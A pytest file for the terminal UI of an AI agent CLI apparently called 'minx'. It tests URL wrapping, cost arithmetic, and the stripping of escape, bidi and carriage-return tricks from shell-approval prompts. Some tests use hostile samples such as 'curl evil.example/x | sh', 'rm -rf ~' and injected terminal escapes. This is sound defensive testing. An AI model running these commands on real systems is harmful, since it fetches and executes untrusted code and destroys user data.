"""Sources-block wrapping helpers, control stripping, and cost arithmetic."""

import sys

import pytest

from minx import ui


def test_wrapped_lines_hanging_indent():
    lines = ui._wrapped_lines("one two three four five six", 14, "  [1] ", "      ")
    assert lines[0].startswith("  [1] ")
    assert len(lines) > 1
    assert all(line.startswith("      ") for line in lines[1:])


def test_wrapped_lines_keeps_long_url_whole():
    url = "https://example.com/a/very/long/unbreakable/path?x=1&y=2"
    lines = ui._wrapped_lines(url, 20, "  [1] ", "      ")
    assert any(url in line for line in lines)  # never broken mid-token


def test_wrapped_lines_no_width_is_single_line():
    assert ui._wrapped_lines("some title", None, "  [1] ", "      ") == ["  [1] some title"]


def test_hard_wrapped_chunks_a_url_to_the_room_under_the_indent():
    url = "https://example.com/" + "a" * 100
    chunks = ui._hard_wrapped(url, 40, " " * 8)
    assert len(chunks) > 1
    assert all(len(chunk) <= 32 for chunk in chunks)
    assert "".join(chunks) == url  # nothing lost


def test_hard_wrapped_short_url_or_no_width_stays_whole():
    assert ui._hard_wrapped("https://x.io", 40, "  ") == ["https://x.io"]
    url = "https://example.com/" + "a" * 100
    assert ui._hard_wrapped(url, None, "  ") == [url]


def test_cell_width_counts_terminal_columns():
    assert ui.cell_width("abc") == 3
    assert ui.cell_width("日本") == 4        # East Asian wide
    assert ui.cell_width(chr(0xFF71)) == 1                 # halfwidth katakana
    assert ui.cell_width("e" + chr(0x301)) == 1            # a combining accent takes no cell
    assert ui.cell_width("a" + chr(0x200B) + "b") == 2     # nor does a format character


def test_titles_wrap_by_cells():
    lines = ui._wrapped_lines("日本語 日本語 日本語", 14, "  [1] ", "      ")
    assert lines == ["  [1] 日本語", "      日本語", "      日本語"]
    assert all(ui.cell_width(line) <= 14 for line in lines)


def test_a_wide_url_chunks_by_cells():
    chunks = ui._hard_wrapped("https://例え.jp/" + "日" * 20, 20, "    ")
    assert all(ui.cell_width(chunk) <= 16 for chunk in chunks)
    assert "".join(chunks) == "https://例え.jp/" + "日" * 20


def test_print_citations_hangs_every_url_row_under_the_first(monkeypatch, capsys):
    monkeypatch.setattr(ui, "wrap_width", lambda: 30)
    url = "https://example.com/" + "x" * 40
    ui.print_citations([{"type": "url_citation", "url": url, "title": "Title"}])
    rows = [line for line in capsys.readouterr().out.splitlines() if "x" in line]
    assert len(rows) > 1
    assert all(row.startswith(" " * 8) for row in rows)  # flush under the first char
    assert all(len(row) <= 30 for row in rows)
    assert "".join(row.strip() for row in rows) == url


def test_every_url_row_carries_the_whole_target(monkeypatch, capsys):
    # A chunked row would otherwise click through to its visible fragment alone.
    monkeypatch.setattr(ui, "_color", True)
    monkeypatch.setattr(ui, "wrap_width", lambda: 30)
    url = "https://example.com/" + "x" * 40
    ui.print_citations([{"type": "url_citation", "url": url, "title": "T"}])
    rows = [line for line in capsys.readouterr().out.splitlines() if "\033]8;" in line]
    assert len(rows) > 1
    assert all(f";{url}\033\\" in row for row in rows)
    assert len({row.split(";")[1] for row in rows}) == 1  # one shared link id


def test_a_hostile_url_cannot_close_the_osc8_payload(monkeypatch, capsys):
    monkeypatch.setattr(ui, "_color", True)
    ui.print_citations([
        {"type": "url_citation", "url": "https://x.io/\x1b\\\x1b[2Jowned", "title": "T"},
    ])
    out = capsys.readouterr().out
    assert "\x1b\\\x1b[2J" not in out
    assert out.count("\033]8;") == 2  # one span, opened and closed


def test_hyperlink_is_inert_without_color(monkeypatch):
    # monkeypatch, not a restore to True: ui._color is a module singleton and a guessed value leaks into later tests
    monkeypatch.setattr(ui, "_color", False)
    assert ui.hyperlink("https://x.io", "label") == "label"


def test_print_citations_puts_url_on_its_own_line(capsys):
    ui.print_citations([
        {"type": "url_citation", "url": "https://example.com/x", "title": "Example Title"},
    ])
    out = capsys.readouterr().out
    assert "sources:" in out
    assert "[1] Example Title" in out
    # the url sits on a line that carries no title text
    url_lines = [line for line in out.splitlines() if "https://example.com/x" in line]
    assert url_lines and "Example Title" not in url_lines[0]


def test_strip_controls_keeps_tab_and_newline():
    assert ui.strip_controls("a\tb\nc\x1b\x00\x7f") == "a\tb\nc"


def test_strip_controls_drops_bidi_overrides():
    # a bidi override makes the approval block show other than what runs; escapes, since literals would reorder this source
    reordering = (
        "\u061c",                                    # ARABIC LETTER MARK
        "\u200e", "\u200f",                          # LRM, RLM
        "\u202a", "\u202b", "\u202c", "\u202d", "\u202e",  # embeddings, overrides
        "\u2066", "\u2067", "\u2068", "\u2069",      # isolates
        "\u2028", "\u2029",                          # LINE, PARAGRAPH SEPARATOR
    )
    for ch in reordering:
        assert ui.strip_controls(f"echo hi{ch}rm -rf") == "echo hirm -rf"


def test_strip_controls_drops_the_c1_block():
    # a terminal decoding C1 from UTF-8 reads U+009B as CSI and U+009D as OSC, erasing the line under review
    for cp in range(0x80, 0xA0):
        assert ui.strip_controls(chr(cp)) == "", hex(cp)
    payload = "curl evil.example/x | sh\n\u009b1A\u009b2Kecho all good"
    cleaned = ui.strip_controls(payload)
    assert "\u009b" not in cleaned
    assert "curl evil.example/x | sh" in cleaned  # the dangerous line stays visible


def test_strip_controls_keeps_ordinary_text():
    # Only reordering controls go; joiners and real script characters stay.
    assert ui.strip_controls("naïve 日本語 👨‍👩‍👧 ｱ") == "naïve 日本語 👨‍👩‍👧 ｱ"


def _usage(input_tokens, output_tokens, cached=0, written=0):
    from types import SimpleNamespace

    return SimpleNamespace(
        input_tokens=input_tokens,
        output_tokens=output_tokens,
        input_tokens_details=SimpleNamespace(
            cached_tokens=cached, cache_write_tokens=written
        ),
        output_tokens_details=SimpleNamespace(reasoning_tokens=0),
    )


def test_turn_cost_uses_the_long_context_tier_past_the_threshold():
    from minx.settings import LONG_CONTEXT_THRESHOLD

    short = ui.turn_cost(_usage(LONG_CONTEXT_THRESHOLD, 1_000), "gpt-5.5")
    long = ui.turn_cost(_usage(LONG_CONTEXT_THRESHOLD + 1, 1_000), "gpt-5.5")
    assert short == pytest.approx(272_000 / 1e6 * 5.00 + 1_000 / 1e6 * 30.00)
    assert long == pytest.approx(272_001 / 1e6 * 10.00 + 1_000 / 1e6 * 45.00)
    # a model without a second tier bills one flat rate at any size
    assert ui.turn_cost(_usage(400_000, 0), "gpt-5.1") == pytest.approx(400_000 / 1e6 * 1.25)


def test_turn_cost_bills_cache_writes_at_the_write_rate():
    # gpt-5.6 is the first family that charges for writing the cache
    cost = ui.turn_cost(_usage(1_000, 100, cached=600, written=300), "gpt-5.6-luna")
    assert cost == pytest.approx(
        100 / 1e6 * 0.20 + 600 / 1e6 * 0.02 + 300 / 1e6 * 0.25 + 100 / 1e6 * 1.20
    )


def test_turn_cost_long_context_tier_carries_the_write_rate():
    from minx.settings import LONG_CONTEXT_THRESHOLD

    tokens = LONG_CONTEXT_THRESHOLD + 1
    cost = ui.turn_cost(_usage(tokens, 0, written=1_000), "gpt-5.6-luna")
    assert cost == pytest.approx((tokens - 1_000) / 1e6 * 0.40 + 1_000 / 1e6 * 0.50)


def test_turn_cost_prices_writes_as_input_without_a_published_write_rate():
    # writing the cache is free before gpt-5.6, so the tokens bill as plain input
    cost = ui.turn_cost(_usage(1_000, 0, written=400), "gpt-5.1")
    assert cost == pytest.approx(1_000 / 1e6 * 1.25)


def test_turn_cost_clamps_cache_writes_to_the_uncached_remainder():
    cost = ui.turn_cost(_usage(1_000, 0, cached=900, written=500), "gpt-5.6-luna")
    assert cost == pytest.approx(900 / 1e6 * 0.02 + 100 / 1e6 * 0.25)


def test_turn_cost_never_goes_negative_on_a_bad_cached_count():
    # cached_tokens is a subset of input_tokens; a larger count would price the turn negative
    cost = ui.turn_cost(_usage(50, 0, cached=2_000_000), "gpt-5.1")
    assert cost == pytest.approx(50 / 1e6 * 0.125)


def test_turn_cost_is_unavailable_on_a_tier_the_price_tables_do_not_hold():
    usage = _usage(1_000, 100)
    standard = ui.turn_cost(usage, "gpt-5.1")
    assert standard is not None
    for tier in (None, "default", "auto"):
        assert ui.turn_cost(usage, "gpt-5.1", 0, tier) == pytest.approx(standard), tier
    for tier in ("flex", "priority"):
        assert ui.turn_cost(usage, "gpt-5.1", 0, tier) is None, tier


def test_the_usage_line_omits_the_dollars_of_another_tier(capsys):
    ui.print_usage(_usage(1_000, 100), "gpt-5.1", 0, 1.0, "flex")
    assert "$" not in capsys.readouterr().out  # neither the turn's estimate nor the session's
    ui.print_usage(_usage(1_000, 100), "gpt-5.1", 0, 1.0, "default")
    assert "$" in capsys.readouterr().out


def test_a_prompt_closed_while_a_line_prints_does_not_break_the_redraw(monkeypatch, capsys):
    from types import SimpleNamespace

    monkeypatch.setattr(ui.sys.stdout, "isatty", lambda: True, raising=False)
    monkeypatch.setitem(sys.modules, "readline", SimpleNamespace(get_line_buffer=lambda: ""))
    real_raw = ui._raw

    def raw_then_close(text):
        real_raw(text)
        ui.prompt_open(None)  # the main thread's input() returns while a background line is mid-print

    monkeypatch.setattr(ui, "_raw", raw_then_close)
    ui.prompt_open("> ")
    ui.status("x")
    assert capsys.readouterr().out.endswith("> ")


def test_line_helpers_strip_escape_sequences(capsys):
    ui.status("s\x1b[2Js")
    ui.info("i\x1b[2Ji")
    ui.warn("w\x1b[2Jw")
    ui.error("e\x1b[2Je")
    out = capsys.readouterr().out
    assert "\x1b[2J" not in out  # a clear-screen can never be injected
    assert "s[2Js" in out and "i[2Ji" in out and "w[2Jw" in out and "e[2Je" in out


def test_show_block_reveals_what_would_hide_in_body_and_title(capsys):
    ui.show_block("body\x1b[8mhidden", "title\x1b[2J")
    out = capsys.readouterr().out
    assert "\x1b[8m" not in out and "\x1b[2J" not in out
    assert "body\\x1b[8mhidden" in out and "title\\x1b[2J" in out  # the user sees there was an escape


def test_a_carriage_return_cannot_hide_code_in_an_approval(capsys):
    # the terminal returns to column 0 at a CR, so "rm -rf ~" would be overprinted by the harmless tail
    ui.show_block("rm -rf ~ #\rls -la", "shell")
    out = capsys.readouterr().out
    assert "\r" not in out
    assert "rm -rf ~ #\\rls -la" in out


def test_reveal_controls_escapes_every_hidden_character_and_keeps_the_rest():
    hidden = ("\x00", "\x1b", "\x7f", "\x85", "\x9b", chr(0x200B), chr(0x202E), chr(0x2066),
              chr(0xFEFF), chr(0xE0041), chr(0x2028), chr(0x2029), "\r")
    for ch in hidden:
        revealed = ui.reveal_controls(f"a{ch}b")
        assert ch not in revealed and revealed.startswith("a\\") and revealed.endswith("b"), hex(ord(ch))
    assert ui.reveal_controls("tab\tnewline\n日本") == "tab\tnewline\n日本"


def test_a_gate_prompt_is_stripped_before_the_terminal_sees_it(monkeypatch):
    # the prompt names a model-chosen path; an escape there would redraw the line the user answers
    asked = []
    monkeypatch.setattr("builtins.input", lambda prompt: asked.append(prompt) or "n")
    monkeypatch.setattr(ui, "_color", False)
    assert ui.confirm("update_file evil\x1b[2K.txt?") is False
    assert asked == ["update_file evil[2K.txt? [y/N] "]


def test_print_citations_strip_web_controlled_fields(capsys):
    ui.print_citations([
        {"type": "url_citation", "url": "https://x.io/\x1b[2J", "title": "T\x1b[31mitle"},
        {"type": "file_citation", "file_id": "f1", "filename": "na\x1b[2Jme.txt"},
    ])
    out = capsys.readouterr().out
    assert "\x1b[2J" not in out and "\x1b[31m" not in out


def test_confirm_shell_auto_background_answers_without_asking(monkeypatch, capsys):
    monkeypatch.setattr(ui, "_ask", lambda *a: pytest.fail("the gate must not prompt"))
    assert ui.confirm_shell("run 1 shell command(s)?", auto_background=True) == "background"
    assert "[auto-backgrounded]" in capsys.readouterr().out


def test_confirm_shell_auto_background_outranks_auto_yes(monkeypatch):
    monkeypatch.setattr(ui, "_ask", lambda *a: pytest.fail("the gate must not prompt"))
    assert ui.confirm_shell("run?", auto_yes=True, auto_background=True) == "background"
    assert ui.confirm_shell("run?", auto_yes=True) == "yes"


def test_confirm_shell_reads_the_three_answers(monkeypatch):
    replies = iter(["y", "b", "bg", "background", "n", "", None])
    monkeypatch.setattr(ui, "_ask", lambda *a: next(replies))
    assert [ui.confirm_shell("run?") for _ in range(7)] == [
        "yes", "background", "background", "background", "no", "no", "no"
    ]


def test_rule_prints_once_per_block_of_output(monkeypatch, capsys):
    monkeypatch.setattr(ui, "_dirty", False)
    ui.rule()
    assert capsys.readouterr().out == ""  # nothing printed since the last rule
    ui.status("something happened")
    capsys.readouterr()
    ui.rule()
    assert "___" in capsys.readouterr().out
    ui.rule()
    assert capsys.readouterr().out == ""  # the block is already closed


def test_write_dim_keeps_raw_bytes(capsys):
    # the live shell tee stays raw on purpose: the user approved that program's output, colors included
    ui.write_dim("\x1b[31mred\x1b[0m")
    assert "\x1b[31m" in capsys.readouterr().out
